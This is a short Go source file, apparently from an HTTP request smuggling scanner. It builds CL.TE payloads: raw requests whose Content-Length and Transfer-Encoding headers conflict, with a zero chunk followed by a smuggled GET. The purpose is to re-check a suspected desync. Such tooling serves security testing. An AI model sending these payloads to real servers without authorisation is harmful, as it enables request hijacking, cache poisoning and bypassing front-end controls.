package payloads

import (
	"fmt"

	"github.com/R0X4R/smuggler/pkg"
)

// CLTEDiff smuggles a full GET behind a zero chunk so a confirmed stall can be re-checked.
func CLTEDiff(t *pkg.Target, headers []string, missing string) []byte {
	return CLTEDiffWith(t, headers, "Transfer-Encoding: chunked", missing)
}

// CLTEDiffWith re-checks a stall using the same Transfer-Encoding header the probe used.
func CLTEDiffWith(t *pkg.Target, headers []string, te, missing string) []byte {
	body := fmt.Sprintf("0\r\n\r\nGET %s HTTP/1.1\r\nHost: %s\r\nX-Ignore: x", missing, t.HostHeader)
	framing := fmt.Sprintf("Content-Length: %d\r\n%s\r\n", len(body), te)
	return []byte(head(t, headers, framing) + body)
}
